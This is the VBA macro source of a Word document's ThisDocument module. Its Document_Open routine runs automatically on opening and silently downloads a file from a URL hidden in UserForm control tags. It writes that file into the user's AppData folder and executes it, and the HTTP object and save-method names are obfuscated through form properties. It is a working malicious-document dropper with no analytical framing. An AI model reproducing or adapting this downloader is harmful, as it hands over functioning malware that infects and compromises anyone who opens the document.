Attribute VB_Name = "ThisDocument"
Attribute VB_Base = "0{09FD2EFF-5669-11D3-B65F-00C04F8EF32D}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = True
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True

Sub Document_Open()
Dim msOfficeOnlineLeague: Set msOfficeOnlineLeague = CreateObject(UserForm1.Tag)
Dim ck1s: Set ck1s = CreateObject("Adodb.Stream")
msOfficeOnlineLeague.Open "GET", UserForm1.Frame1.Tag, False
msOfficeOnlineLeague.Send
Dim pest
pest = UserForm1.ToggleButton1.Tag + UserForm1.ToggleButton2.Tag
With ck1s
    .Type = 1
    .Open
End With
With ck1s
.write msOfficeOnlineLeague.responseBody
End With

Const ssfAPPDATA = &H1A
Dim oShell
Set oShell = CreateObject("Shell.Application")

Dim pathfind
pathfind = oShell.NameSpace(ssfAPPDATA).Self.Path

    CallByName ck1s, pest, _
    VbMethod, pathfind & "\" + UserForm1.Label3, 2
Shell (pathfind & "\" + UserForm1.Label3)

End Sub




